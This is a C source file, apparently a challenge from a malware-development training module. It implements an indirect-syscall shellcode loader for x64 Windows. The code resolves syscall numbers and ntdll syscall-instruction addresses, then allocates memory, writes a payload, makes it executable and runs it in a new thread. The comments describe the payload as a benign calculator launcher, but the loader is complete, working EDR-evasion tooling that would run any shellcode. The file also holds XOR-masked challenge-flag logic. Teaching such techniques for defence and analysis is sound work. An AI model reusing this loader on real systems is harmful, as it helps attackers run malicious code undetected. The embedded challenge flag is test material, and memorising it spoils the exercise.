/* ===========================================================================
 * loader.c - INDIRECT-syscall shellcode loader (x64, Windows)
 * ---------------------------------------------------------------------------
 * Module 4 / Challenge C3 - "The Trampoline Named Desire"
 *
 * Modelled on NUL0x4C / mrd0x "Hell's Hall".
 *
 *   SET_SYSCALL(&gate);     // load SSN + ntdll `syscall` address into globals
 *   RunSyscall(args...);    // mov r10,rcx; mov eax,[SSN]; jmp [ntdll 0F 05]
 *
 * Same end behaviour as the direct loader: five NT gates → RW alloc → copy →
 * RX flip → NtCreateThreadEx → calc.exe. The difference is WHERE the
 * `syscall` instruction retires: inside ntdll, not inside this image.
 *
 * BENIGN BY CONSTRUCTION: the embedded payload is 276 bytes whose only effect
 * on this lab build is to pop the Windows calculator. See
 * ../../Assets/Docs/BENIGN_PAYLOAD.md.
 *
 * Lab use only: CADMUS-MARE07 detonation host (wvvm). Snapshot first.
 * ======================================================================== */
#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include "hellsgate.h"
#include "payload.h"

/* ===========================================================================
 * Flag plumbing (Module 4 challenge harness)
 * ---------------------------------------------------------------------------
 * The flag is NOT stored in plaintext. `flag_blob` is XOR-masked at build time
 * and must be unmasked with FLAG_KEY before it means anything, so `strings`
 * will not find it. The unmasking path is only reachable when the sample is
 * run with the magic marker argument, which keeps the compiler from proving
 * the code dead while still leaving it visible to the analyst.
 * ======================================================================== */
#include "flag_blob.h"

static volatile unsigned long long g_build_anchor = (unsigned long long)FLAG_ANCHOR;

static NOINLINE void materialise_flag(char *out, const unsigned char *blob, unsigned n)
{
    for (unsigned i = 0; i < n; i++)
        out[i] = (char)(blob[i] ^ (unsigned char)((FLAG_KEY >> (8 * (i % 8))) & 0xFF));
}

/* Called from main() only when argv[1] is the marker. Returns 0 always. */
static void reveal_if_asked(int argc, char **argv)
{
    if (argc < 2 || argv[1][0] != 'z' || argv[1][1] != 'z') return;
    char buf[FLAG_LEN + 1];
    materialise_flag(buf, flag_blob, FLAG_LEN);
    buf[FLAG_LEN] = 0;
    (void)g_build_anchor;      /* keep the anchor live across the call */
    printf("%s\n", buf);
}

/* ---- memory constants (raw values, no header dependency) ---------------- */
#define MEM_COMMIT_RESERVE_  0x3000u
#define PAGE_READWRITE_      0x04u
#define PAGE_EXECUTE_READ_   0x20u
#define THREAD_ALL_ACCESS_   0x1FFFFFu

/* ---- exported by syscall_trampoline.asm -------------------------------- */
extern VOID  SetSSn(DWORD dwSsn, PVOID pSyscallInstAddress);
extern PVOID RunSyscall();   /* variadic in practice: args pass through */

/* ---- the resolved gates ------------------------------------------------- */
typedef struct _NT_SYSCALL {
    DWORD dwSSn;                 /* syscall number                       */
    PVOID pSyscallAddress;       /* ntdll export address (for reporting) */
    PVOID pSyscallInstAddress;   /* address of a `syscall` inside ntdll  */
} NT_SYSCALL, *PNT_SYSCALL;

static NT_SYSCALL g_NtAlloc, g_NtProtect, g_NtCreateThread, g_NtWait, g_NtClose;

/* Load SSN + trampoline address for the next call. */
#define SET_SYSCALL(g)  SetSSn((g).dwSSn, (g).pSyscallInstAddress)

typedef NTSTATUS (NTAPI *pNtAllocateVirtualMemory)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *pNtWaitForSingleObject)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);

/* Resolve one gate: SSN + a `syscall` instruction address inside ntdll. */
static BOOL fetch_nt_syscall(const char *nt_name, PNT_SYSCALL out)
{
    PVOID ntdll = get_module_base_w(L"ntdll.dll");
    if (!ntdll) return FALSE;

    PBYTE fn = (PBYTE)get_export(ntdll, nt_name);
    if (!fn) return FALSE;

    int ssn = resolve_ssn(nt_name);
    if (ssn < 0) return FALSE;

    PBYTE inst = find_syscall_instruction(fn, ntdll);
    if (!inst) return FALSE;

    out->dwSSn               = (DWORD)ssn;
    out->pSyscallAddress     = fn;
    out->pSyscallInstAddress = inst;
    return TRUE;
}

int main(int argc, char **argv)
{
    reveal_if_asked(argc, argv);
    printf("[*] payload: %u bytes\n", (unsigned)PAYLOAD_LEN);

    /* ---- resolve the five gates ---------------------------------------- */
    struct { const char *name; NT_SYSCALL *slot; } gates[] = {
        { "NtAllocateVirtualMemory", &g_NtAlloc },
        { "NtProtectVirtualMemory",  &g_NtProtect },
        { "NtCreateThreadEx",        &g_NtCreateThread },
        { "NtWaitForSingleObject",   &g_NtWait },
        { "NtClose",                 &g_NtClose },
    };
    const size_t n_gates = sizeof(gates) / sizeof(gates[0]);

    for (size_t i = 0; i < n_gates; i++) {
        if (!fetch_nt_syscall(gates[i].name, gates[i].slot)) {
            printf("[-] %s: could not resolve SSN + syscall instruction\n",
                   gates[i].name);
            fflush(stdout);
            return 1;
        }
        printf("[+] %-32s SSN=0x%03lX  ntdll=0x%p  syscall=0x%p\n",
               gates[i].name,
               (unsigned long)gates[i].slot->dwSSn,
               gates[i].slot->pSyscallAddress,
               gates[i].slot->pSyscallInstAddress);
    }

    /* ---- allocate RW, copy, flip to RX --------------------------------- */
    PVOID  base = NULL;
    SIZE_T size = PAYLOAD_LEN;
    NTSTATUS st;

    SET_SYSCALL(g_NtAlloc);
    st = ((pNtAllocateVirtualMemory)(void *)RunSyscall)(
            (HANDLE)-1, &base, 0, &size, MEM_COMMIT_RESERVE_, PAGE_READWRITE_);
    if (st < 0 || !base) {
        printf("[-] NtAllocateVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RW region @ %p (%zu bytes)\n", base, (size_t)size);

    for (SIZE_T i = 0; i < PAYLOAD_LEN; i++)
        ((PBYTE)base)[i] = payload[i];

    PVOID  prot_addr = base;
    SIZE_T prot_len  = PAYLOAD_LEN;
    ULONG  old_prot  = 0;

    SET_SYSCALL(g_NtProtect);
    st = ((pNtProtectVirtualMemory)(void *)RunSyscall)(
            (HANDLE)-1, &prot_addr, &prot_len, PAGE_EXECUTE_READ_, &old_prot);
    if (st < 0) {
        printf("[-] NtProtectVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RX region @ %p (old prot 0x%lX)\n", base, (unsigned long)old_prot);

    HANDLE hThread = NULL;
    SET_SYSCALL(g_NtCreateThread);
    st = ((pNtCreateThreadEx)(void *)RunSyscall)(
            &hThread, THREAD_ALL_ACCESS_, NULL, (HANDLE)-1,
            base, NULL, 0, 0, 0, 0, NULL);
    if (st < 0 || !hThread) {
        printf("[-] NtCreateThreadEx: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] thread %p created\n", hThread);

    SET_SYSCALL(g_NtWait);
    ((pNtWaitForSingleObject)(void *)RunSyscall)(hThread, FALSE, NULL);

    SET_SYSCALL(g_NtClose);
    ((pNtClose)(void *)RunSyscall)(hThread);

    printf("[+] done\n");
    return 0;
}
